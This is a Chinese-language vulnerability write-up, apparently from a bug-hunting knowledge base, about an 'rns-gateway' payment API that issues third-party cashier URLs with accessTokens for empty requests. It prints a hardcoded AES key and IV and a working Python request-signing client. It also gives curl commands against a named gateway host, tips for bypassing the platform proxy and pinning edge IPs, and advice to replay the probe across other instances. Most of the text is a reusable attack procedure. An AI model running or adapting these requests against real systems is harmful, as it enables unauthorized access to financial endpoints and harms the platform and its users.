# rns-gateway 边缘 /rns-client counter 四条 JumpUrl 端点：空请求体即签发第三方收银台凭证 URL（零资金前置）

## 1. 适用面

- 目标形态：`rns-gateway`（Spring Cloud Gateway 前置）+ `rns-client` 会员端微服务族。
  - 会员路径前缀 `/rns-client/*`；命中响应带 `x-response-encrypted: true`、`x-ratelimit`。
  - 值是「rns 线第 N 个边缘实例」——同族实例逐个试，只换 Host（和边缘 IP），不换信封密钥。
- 问题本质：**资金类「跳转凭证签发」接口把余额 / 订单 / 金额 / 支付密码 / 稽核流水的前置校验全部省略**，只校验会员会话即签发。
- 判据一句话：空对象 `{}` 加密后打四条 `*JumpUrl`，回 `code:200` 且 body 是带 `accessToken` 的第三方收银台 URL ⇒ 成立。

## 2. 前置条件（缺一不可）

1. **一枚有效会员 JWT**：本族可自助注册取得，无需实名、无需充值；`Authorization` 放 JWT **原值，不加 `Bearer`**。
2. **加密信封**（与 kb#570 同契约）：
   - `body = base64(AES-128-CBC-PKCS7(明文JSON, key, IV))`，**key = IV = `64xiq4pD8WQPKlG0`**（16 字节 ASCII，前端 bundle 硬编码）。
   - `sign = base64(HMAC-SHA1(body_b64 + str(nonce) + str(timestamp), key))`
   - `token` 头 = `base64(AES-128-CBC-PKCS7(JSON{encrypted,nonce,timestamp,sign,gzipped}, key, IV))`
   - nonce / timestamp 的字符串形态按目标前端 bundle 现取（本族 nonce 32 位 hex、timestamp 毫秒）；构造不对时用 kb#570 的三态判据定位（裸 404 / 88B 双重包裹 404 / 108B 5004）。
3. **固定头**：`M: S2MF`（商户码，按站替换）/ `Ct: 6` / `x-sys: 1` / `Content-Type: application/json`。
4. **必须直连**：`curl --noproxy '*'`（或 requests `trust_env=False` / urllib `ProxyHandler({})`）。走平台流量代理是最常见假阴性。
   建议 `--resolve <gw-host>:443:<边缘IP>` 钉死单 IP，保 TLS 指纹一致、避免 DNS 抖动。
5. 请求节奏 ≥6s；零写入、零金额、零提现提交、**不访问任何第三方收银台域**。

## 3. 信封最小实现（Python）

```python
#!/usr/bin/env python3
# rns_client.py —— rns-gateway 会员端信封构造/解析（AES-128-CBC-PKCS7, key=IV）
import base64, json, hmac, hashlib, time, uuid
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

KEY = b"64xiq4pD8WQPKlG0"

def aes_enc(plain: bytes) -> str:
    return base64.b64encode(
        AES.new(KEY, AES.MODE_CBC, KEY).encrypt(pad(plain, 16))
    ).decode()

def aes_dec(b64: str) -> dict:
    raw = AES.new(KEY, AES.MODE_CBC, KEY).decrypt(base64.b64decode(b64))
    return json.loads(unpad(raw, 16))

def build(obj: dict):
    """返回 (body_b64, token_envelope_b64)"""
    body = aes_enc(json.dumps(obj, separators=(",", ":")).encode())
    nonce = uuid.uuid4().hex
    ts = str(int(time.time() * 1000))
    sign = base64.b64encode(
        hmac.new(KEY, (body + nonce + ts).encode(), hashlib.sha1).digest()
    ).decode()
    env = aes_enc(json.dumps({
        "encrypted": body, "nonce": nonce, "timestamp": ts,
        "sign": sign, "gzipped": False,
    }, separators=(",", ":")).encode())
    return body, env
```

发请求用 curl（配合 `--resolve` 最省事）：

```bash
HOST=gw.gwpg1.cc          # 换成目标边缘
IP=<边缘IP>
TK='<MEMBER_JWT>'         # 原值，不加 Bearer
BODY=$(python3 -c 'from rns_client import aes_enc; print(aes_enc(b"{}"))')
ENV=$(python3 -c 'from rns_client import build; print(build({})[1])')

curl -sk --noproxy '*' --resolve "$HOST:443:$IP" \
  -X POST "https://$HOST/rns-client/counter/counter/withdrawJumpUrl" \
  -H "Authorization: $TK" -H 'M: S2MF' -H 'Ct: 6' -H 'x-sys: 1' \
  -H "token: $ENV" -H 'Content-Type: application/json' \
  --data-binary "$BODY" -o resp.bin -D resp.hdr -w '%{http_code} %{size_download}\n'

python3 -c 'import sys; from rns_client import aes_dec; print(aes_dec(open("resp.bin").read()))'
```

## 4. 复现步骤

### 4.0 资金状态基线（先自证"零前置"，否则结论不成立）

```bash
# P0 会员信息
POST /rns-client/member/memberInfo            body=AES({"clientType":6})
#   -> 200 / 920B；解密 username / merchantCode / currency=CNY / payPwd=true / mobile="" / status=0

# P1 余额
POST /rns-client/balance/allBalance           body=AES({})
#   -> 200 / 192B / md5 d0b1183717d0b09448bb9ab964badbb2
#   -> {"id":"<MEMBER_ID>","balance":0.0,"safeBalance":0.0,"freezeBalance":0.0}

# P2 提现记录
POST /rns-client/payment/withdraw/page/query  body=AES({"pageNo":1,"pageSize":10})
#   -> 200 / 172B；{"data":[],"totalCount":0,"totalPage":0}

# P3 稽核/当日提现次数
POST /rns-client/payment/withdrawCheckInfo    body=AES({})
#   -> 200 / 128B；{"needVbaSum":0.0,"dayWithdrawTimes":0}
```

三项不利条件同时成立 = 余额 0、零提现记录、零稽核门槛。

### 4.1 四条签发端点：空体即成功（唯一变量 = 路径）

| # | 路径 | 明文 body | 实测回显 |
|---|---|---|---|
| J1 | `/rns-client/counter/counter/withdrawJumpUrl` | `AES({})` | 200/768B `rl=999`，body=第三方 `.../counter/withdrawal?...&accessToken=<274字符>&randomKey=...&walletMemberId=<WALLET_ID>&jumpType=1` |
| J2 | `/rns-client/counter/v2/counter/depositJumpUrl` | `AES({})` | 200/856B，body.depositUrl=`.../counter/deposit?...&accessToken=<281字符>&...&walletMemberId=<WALLET_ID>&checkPhone=true`，`hasFee=false` |
| J3 | `/rns-client/payment/counter/getProcessJumpUrl` | `AES({})` | 200/792B，body=`.../counter/ordercashier?...&accessToken=<281字符>&...&walletMemberId=<WALLET_ID>` |
| J4 | `/rns-client/counter/counter/bindManageJumpUrl` | `AES({})` | 200/832B，body=`.../counter/payment-account/type-all?...&accessToken=<290字符>&...` |

四条的密文响应解密后均为：

```json
{"body":"https://<THIRD_PARTY_CASHIER_HOST>/counter/...?mchId=<MCH_ID>&sourceMemberId=<MEMBER_ID>&accessToken=<...>&randomKey=<...>&walletMemberId=<WALLET_ID>...",
 "msg":"成功","code":200,"success":true}
```

要点：
- **`mchId` / `sourceMemberId` / `walletMemberId` 全部由服务端派生**，客户端不可控（这点对定级很关键：不能顺手写成"可改钱包号"）。
- 无订单号、无金额、无通道选择、无支付密码、无余额校验——请求体是纯空对象。
- 同一账号可反复签发（无限次），无频率/次数限制。

### 4.2 对照组：证明是"前置校验缺失"而不是"整条信道被墙"

同宿主、同 JWT、同一条信道上打 5 条**资金写面**：

```bash
POST /rns-client/payment/withdraw/submit        body=AES({})  -> {"body":null,"msg":"No static resource payment/withdraw/submit.","code":400,"success":false}
POST /rns-client/payment/withdraw/create        body=AES({})  -> "No static resource payment/withdraw/create."
POST /rns-client/counter/counter/withdrawSubmit body=AES({})  -> "No static resource counter/counter/withdrawSubmit."
POST /rns-client/payment/addBankCard            body=AES({})  -> "No static resource payment/addBankCard."
POST /rns-client/payment/deposit/create         body=AES({})  -> "No static resource payment/deposit/create."
```

判据逻辑：
- 这 5 条回的是**下游应用自己的文案**（128–152B，`x-response-encrypted` 与 `x-ratelimit` 均在）⇒ 请求真实穿过网关、到达下游 rns-client 应用，只是下游没挂这个 handler。
- J1–J4 在同一条信道上回的是 `code:200` 业务体 ⇒ 签发端点是真实 handler、真实执行业务并成功。
- 因此「不校验资金前置」是业务逻辑结论，不是网络拦截假象。

> 附带结论：本族**本实例没有本地提现提交面**，出款结构性外移到第三方收银台——这也是为什么该漏洞止步于「签发」而非「实际出款」。

### 4.3 新判据：accessToken 跨实例密文前缀比对（判定共享签发器 + 静态 IV）

AES-CBC 在 **固定 key + 固定 IV** 下是确定性加密：明文前缀相同 ⇒ 密文前缀逐字节相同。利用这点做跨实例同源判定：

1. 收集同族各边缘实例同名端点返回的 `accessToken`；
2. 去掉前导十进制长度串（形如 `215058` + 密文），逐字符比对；
3. 判据：
   - 同一页面族的密文载荷**前 21 字符完全相同**
     - 提现页族：`AoguTBelEOWmrGLA6fNo`
     - 充值页族：`XltO87OrfM%2BVjd4irp6xZ`
   - 多对样本另有 25 字符公共后缀（LCS=25）；
   - 跨 4 个边缘实例（含本实例）成立；另有 2 对跨宿主逐字节全等。
4. 结论：**这些实例共用同一签发服务与同一静态 IV**，`accessToken` 是确定性派生，**不是一次性随机凭证**。
   - 与「不可解包伪造」并不矛盾：不可伪造 ≠ 一次性；我们证明的是「可判定同源、非一次性」。

### 4.4 影响定级（medium，诚实口径）

**observed（已自证）**
- 该边缘实例上重复成立：余额 0.0 / 提现记录 0 条 / needVbaSum=0.0 的会员，可无限次取得带 `accessToken` 的第三方收银台入口 URL（提现页 / 充值页 / 收银台 / 收款账户管理四个入口）。
- URL 中的 `mchId` / `sourceMemberId` / `walletMemberId` 由服务端派生，客户端不可控。
- `accessToken` 密文跨实例共享固定前缀 ⇒ 共享签发器 + 静态 IV，凭证非一次性随机。

**未自证（故不上调 critical/high）**
- 未访问第三方收银台域，未验证该 `accessToken` 在第三方侧是否复查余额/风控、有效期与一次性。
- 未提交任何充值/提现动作，「可实际入金或上分」未证。

定性与同族历史 finding 同族：**资金前置校验位置外移至第三方**。

**证伪条件**
1. 若第三方 `/counter/deposit`、`/counter/withdrawal` 自行复查余额并拒绝 0 余额 ⇒ 降级为「校验位置后移」。
2. 若 `accessToken` 在第三方首次使用即失效且不绑定会话 ⇒ 「非一次性」需重判（但仍证明签发侧不绑定订单上下文）。
3. 若该端点后续加入订单号/金额/余额前置 ⇒ 本条归零。

## 5. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| HTTP 200 / 108B，解密 `{"code":5004,"msg":"您的登录状态已失效"}` | 网关三层全过、进入应用层，但 Authorization 位无效；JWT 失效或加了 `Bearer` |
| HTTP 200 / 88B，解密是双重序列化 `"{\"code\":404...}"` | sign 与 body+nonce+timestamp 不匹配（hmac 拼接顺序/编码错） |
| HTTP 404 + 长度 0（裸空） | token 信封 AES 解不开 / 顶层键不是 `{encrypted,nonce,timestamp,sign,gzipped}` / timestamp 超出时效窗 |
| `TLS EOF` / `000` / 响应被改写 | 走了平台代理，加 `--noproxy '*'`；必要时 `--resolve` 钉 IP |
| 签发端点回 `No static resource ...` | 打到不承载该 handler 的实例/路径前缀（例如打到前端域），换同后端 api 域名或换边缘实例 |
| 解密报 padding 错 | 响应没被加密（错误页/网关层拦截页），先看 `x-response-encrypted` 头 |
| 拿到 URL 但 `accessToken` 长度异常短 | 可能命中了另一种信封（`Ct` 头不对），`Ct: 6` 是会员端加密态 |

## 6. 复用与横向

- 打任何 rns 线新边缘实例时，四条 `*JumpUrl` 是最低成本的前置校验探针：**一条空体请求就能判定该实例是否存在资金前置缺失**。
- 横向时只换 Host/IP，信封 key、头族、路径前缀全部复用。
- 加密契约与三态判据见 kb#570；会员端其它「单字段即可自设 / 零凭据可读」的资产见同族条目，本条的增量只在「签发侧不校验资金前置」与「跨实例静态 IV 判定」两点，不要重复上报。
- 红线：拿到 URL 后**不要打开**，不要向第三方发起任何请求，不要提交充值/提现。